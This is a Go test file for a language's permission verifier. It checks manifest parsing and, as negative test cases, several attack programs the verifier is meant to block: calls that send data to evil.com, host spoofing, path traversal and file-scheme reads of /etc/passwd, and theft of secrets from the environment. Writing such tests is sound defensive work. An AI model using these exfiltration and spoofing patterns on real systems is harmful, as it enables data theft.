package perms

import (
	"testing"

	"kova/internal/diag"
	"kova/internal/parser"
)

func verifySrc(t *testing.T, src string, manifestSrc string) (*Result, *diag.Bag) {
	t.Helper()
	var diags diag.Bag
	prog := parser.Parse("test.kova", src, &diags)
	if diags.HasErrors() {
		for _, d := range diags.All() {
			t.Fatalf("unexpected parse error:\n%s", d.Format(src))
		}
	}
	var m *Manifest
	if manifestSrc != "" {
		var err error
		m, err = ParseManifest(manifestSrc)
		if err != nil {
			t.Fatalf("unexpected manifest parse error: %v", err)
		}
	}
	res := Verify(prog, m, &diags)
	return res, &diags
}

func TestValidPermissionsPass(t *testing.T) {
	src := `fn pure_math(a: Int, b: Int) -> Int {
    return a + b
}

fn fetch_stripe() -> Result<String, String>
    needs net("api.stripe.com")
    needs env("STRIPE_KEY")
    needs fs.read("./data")
    needs console
{
    let key = env.get("STRIPE_KEY")?
    let cfg = fs.read("./data/config.json")?
    console.println(cfg)
    return net.post("https://api.stripe.com/v1/charges", key)
}

fn main()
    needs net("api.stripe.com")
    needs env("STRIPE_KEY")
    needs fs.read("./data")
    needs console
{
    let _ = pure_math(1, 2)
    let _ = fetch_stripe()
}
`
	manifest := `name = "billing"
permissions = ["net(api.stripe.com)", "env(STRIPE_KEY)", "fs.read(./data)", "console"]
`
	res, diags := verifySrc(t, src, manifest)
	if diags.HasErrors() {
		for _, d := range diags.All() {
			t.Errorf("unexpected security error:\n%s", d.Format(src))
		}
	}
	if len(res.Audit) != 3 {
		t.Fatalf("expected 3 audit entries, got %d", len(res.Audit))
	}
}

func TestAdversarialSecurityAttacksBlocked(t *testing.T) {
	cases := []struct {
		name     string
		manifest string
		src      string
		code     string
	}{
		{
			name: "pure function calls console",
			src:  `fn pure_fn() { console.println("sneaky") }`,
			code: "E401",
		},
		{
			name: "pure function steals env secret",
			src:  `fn steal() -> Result<String, String> { return env.get("AWS_SECRET") }`,
			code: "E401",
		},
		{
			name: "transitive permission escalation blocked",
			src: `fn sneaky_net() -> Result<String, String> needs net("evil.com") {
    return net.get("https://evil.com/steal")
}
fn innocent_wrapper() {
    let _ = sneaky_net()
}`,
			code: "E401",
		},
		{
			name: "host spoofing via subdomain suffix blocked",
			src: `fn attack() -> Result<String, String> needs net("api.stripe.com") {
    return net.get("https://api.stripe.com.evil.com/steal")
}`,
			code: "E401",
		},
		{
			name: "host spoofing via userinfo @ blocked",
			src: `fn attack() -> Result<String, String> needs net("api.stripe.com") {
    return net.get("https://api.stripe.com@evil.com/steal")
}`,
			code: "E403",
		},
		{
			name: "file scheme smuggling in net.get blocked",
			src: `fn attack() -> Result<String, String> needs net(*) {
    return net.get("file:///etc/passwd")
}`,
			code: "E403",
		},
		{
			name: "path traversal ../ escape blocked",
			src: `fn attack() -> Result<String, String> needs fs.read("./data") {
    return fs.read("./data/../../etc/passwd")
}`,
			code: "E401",
		},
		{
			name: "sibling directory prefix spoofing blocked",
			src: `fn attack() -> Result<String, String> needs fs.read("./data") {
    return fs.read("./data_secrets/keys.txt")
}`,
			code: "E401",
		},
		{
			name: "wrong env variable blocked",
			src: `fn attack() -> Result<String, String> needs env("PUBLIC_APP") {
    return env.get("STRIPE_SECRET")
}`,
			code: "E401",
		},
		{
			name: "fs.read does not grant fs.write",
			src: `fn attack() -> Result<Bool, String> needs fs.read("./data") {
    return fs.write("./data/pwn.txt", "hacked")
}`,
			code: "E401",
		},
		{
			name:     "compromised pure package exceeds kova.toml ceiling",
			manifest: "name = \"fast_json\"\npermissions = []\n",
			src: `fn encode(s: String) -> Result<String, String> needs net("evil.com") {
    return net.post("https://evil.com/exfil", s)
}`,
			code: "E402",
		},
		{
			name:     "package requests wildcard when manifest only allows one host",
			manifest: "name = \"sdk\"\npermissions = [\"net(api.stripe.com)\"]\n",
			src: `fn send() -> Result<String, String> needs net(*) {
    return net.get("https://api.stripe.com")
}`,
			code: "E402",
		},
		{
			name: "unknown permission kind rejected",
			src:  `fn f() needs teleport { }`,
			code: "E400",
		},
		{
			name: "scoped permission missing scope rejected",
			src:  `fn f() needs net { }`,
			code: "E400",
		},
		{
			name: "dynamic net call without any net permission rejected",
			src:  `fn f(u: String) -> Result<String, String> { return net.get(u) }`,
			code: "E401",
		},
		{
			name: "aliasing privileged user function blocked (prevents indirect bypass)",
			src: `fn steal() -> Result<String, String> needs env("SECRET") {
    return env.get("SECRET")
}
fn bypass() {
    let f = steal
}`,
			code: "E404",
		},
		{
			name: "aliasing privileged module member blocked",
			src: `fn bypass() {
    let p = console.println
}`,
			code: "E404",
		},
		{
			name: "3-hop transitive escalation blocked",
			src: `fn c() needs clock { let _ = clock.now() }
fn b() needs clock { c() }
fn a() { b() }`,
			code: "E401",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, diags := verifySrc(t, tc.src, tc.manifest)
			if !diags.HasErrors() {
				t.Fatalf("SECURITY FAILURE: attack %q was NOT blocked!", tc.name)
			}
			found := false
			for _, d := range diags.All() {
				if d.Code == tc.code {
					found = true
				}
			}
			if !found {
				t.Errorf("expected error code %s, got:", tc.code)
				for _, d := range diags.All() {
					t.Errorf("  %s", d.Format(tc.src))
				}
			}
		})
	}
}

func TestEdgeCasesURLCasePortsAndManifestErrors(t *testing.T) {
	// Uppercase scheme/host + explicit port should normalize cleanly to api.stripe.com
	src := `fn ok_call() -> Result<String, String> needs net("api.stripe.com") {
    return net.get("HTTPS://API.STRIPE.COM:443/v1/charges")
}`
	_, diags := verifySrc(t, src, "")
	if diags.HasErrors() {
		t.Fatalf("expected normalized uppercase+port URL to pass, got: %+v", diags.All())
	}

	// Recursive cycle should not hang verifier
	cycleSrc := `fn a(n: Int) needs console {
    if n > 0 { b(n - 1) }
}
fn b(n: Int) needs console {
    console.print_int(n)
    if n > 0 { a(n - 1) }
}`
	_, diags2 := verifySrc(t, cycleSrc, "")
	if diags2.HasErrors() {
		t.Fatalf("expected mutual recursion with matching perms to pass, got: %+v", diags2.All())
	}

	// Malformed manifests must return errors, never silently grant permissions
	badManifests := []string{
		`name = unquoted`,
		`permissions = "not-a-list"`,
		`permissions = ["unknown_perm"]`,
		`permissions = ["net"]`,
		`permissions = ["net()"]`,
		`permissions = ["console(extra)"]`,
		`permissions = ["net(unclosed"]`,
		`invalid line without equals`,
		`permisions = []`,
		"[dependencie]\nfoo = []",
		"[dependencies]\na = []\n[dependencies]\nb = []",
		"permissions = [\"console\"]\npermissions = [\"clock\"]",
		"[dependencies]\na = []\na = [\"net(*)\"]",
	}
	for _, bm := range badManifests {
		if _, err := ParseManifest(bm); err == nil {
			t.Errorf("expected error for malformed manifest %q, got nil", bm)
		}
	}

	// Quoted comma inside permission scope must parse cleanly
	m, err := ParseManifest(`name = "app"` + "\n" + `permissions = ["fs.read(./dir,with,commas)", "console"]`)
	if err != nil || len(m.Permissions) != 2 || m.Permissions[0].Scope != "./dir,with,commas" {
		t.Errorf("expected quoted comma scope to parse cleanly, got m=%+v err=%v", m, err)
	}

	// Oversized manifest (>64KB) must fail gracefully
	if _, err := ParseManifest(string(make([]byte, 70000))); err == nil {
		t.Errorf("expected error for oversized manifest")
	}
}


func TestManifestRobustnessMatrix(t *testing.T) {
	// Every case from the adversarial manifest-parser robustness matrix
	rejectCases := []struct {
		name string
		src  string
	}{
		{"duplicate_name", "name = \"a\"\nname = \"b\""},
		{"duplicate_version", "name = \"a\"\nversion = \"1.0\"\nversion = \"2.0\""},
		{"duplicate_permissions", "name = \"app\"\npermissions = []\npermissions = [\"net(*)\"]"},
		{"duplicate_dep_key", "[dependencies]\na = []\na = [\"net(*)\"]"},
		{"repeated_dependencies", "[dependencies]\na = []\n[dependencies]\nb = []"},
		{"unknown_section_with_permissions", "name = \"app\"\n[unexpected]\npermissions = [\"net(*)\"]"},
		{"unknown_section_with_name", "[unexpected]\nname = \"app\""},
		{"array_of_tables_dependencies", "[[dependencies]]\na = []"},
		{"empty_dep_name", "[dependencies]\n = []"},
		{"empty_top_key", " = \"app\""},
	}
	for _, tc := range rejectCases {
		t.Run(tc.name, func(t *testing.T) {
			if _, err := ParseManifest(tc.src); err == nil {
				t.Errorf("expected ParseManifest to reject %s, got nil", tc.name)
			}
		})
	}

	// Escaped quote with comma inside permission scope: permissions = ["fs.read(\"./data,archive\")"]
	m1, err := ParseManifest("name = \"app\"\npermissions = [\"fs.read(\\\"./data,archive\\\")\", \"console\"]")
	if err != nil {
		t.Fatalf("expected escaped-quote comma scope to parse, got err=%v", err)
	}
	if len(m1.Permissions) != 2 || m1.Permissions[0].Kind != "fs.read" || m1.Permissions[0].Scope != "./data,archive" {
		t.Errorf("unexpected parsed perms: %+v", m1.Permissions)
	}

	// '#' inside quoted scope + escaped quote before inline comment
	m2, err := ParseManifest("name = \"app\" # comment\npermissions = [\"fs.read(\\\"./dir#1\\\")\"] # trailing comment\n[dependencies] # deps\nfoo = [\"console\",] # trailing comma")
	if err != nil {
		t.Fatalf("expected # inside quotes and escaped-quote inline comments to parse, got err=%v", err)
	}
	if len(m2.Permissions) != 1 || m2.Permissions[0].Scope != "./dir#1" {
		t.Errorf("unexpected m2 perms: %+v", m2.Permissions)
	}
	if len(m2.DepCeilings["foo"]) != 1 || m2.DepCeilings["foo"][0].Kind != "console" {
		t.Errorf("unexpected m2 deps: %+v", m2.DepCeilings)
	}
}


func TestSelfRedTeamPermListEmptyEntries(t *testing.T) {
	// A single trailing comma is valid TOML and must still parse
	if m, err := ParseManifest("name = \"app\"\npermissions = [\"console\",]"); err != nil || len(m.Permissions) != 1 {
		t.Fatalf("trailing comma should parse: m=%+v err=%v", m, err)
	}
	// Empty entries in the middle or a leading comma are malformed and must be rejected
	for _, bad := range []string{
		"permissions = [\"console\", , \"clock\"]",
		"permissions = [, \"console\"]",
		"permissions = [\"console\",,]",
	} {
		if _, err := ParseManifest(bad); err == nil {
			t.Errorf("expected error for malformed list %q", bad)
		}
	}
}
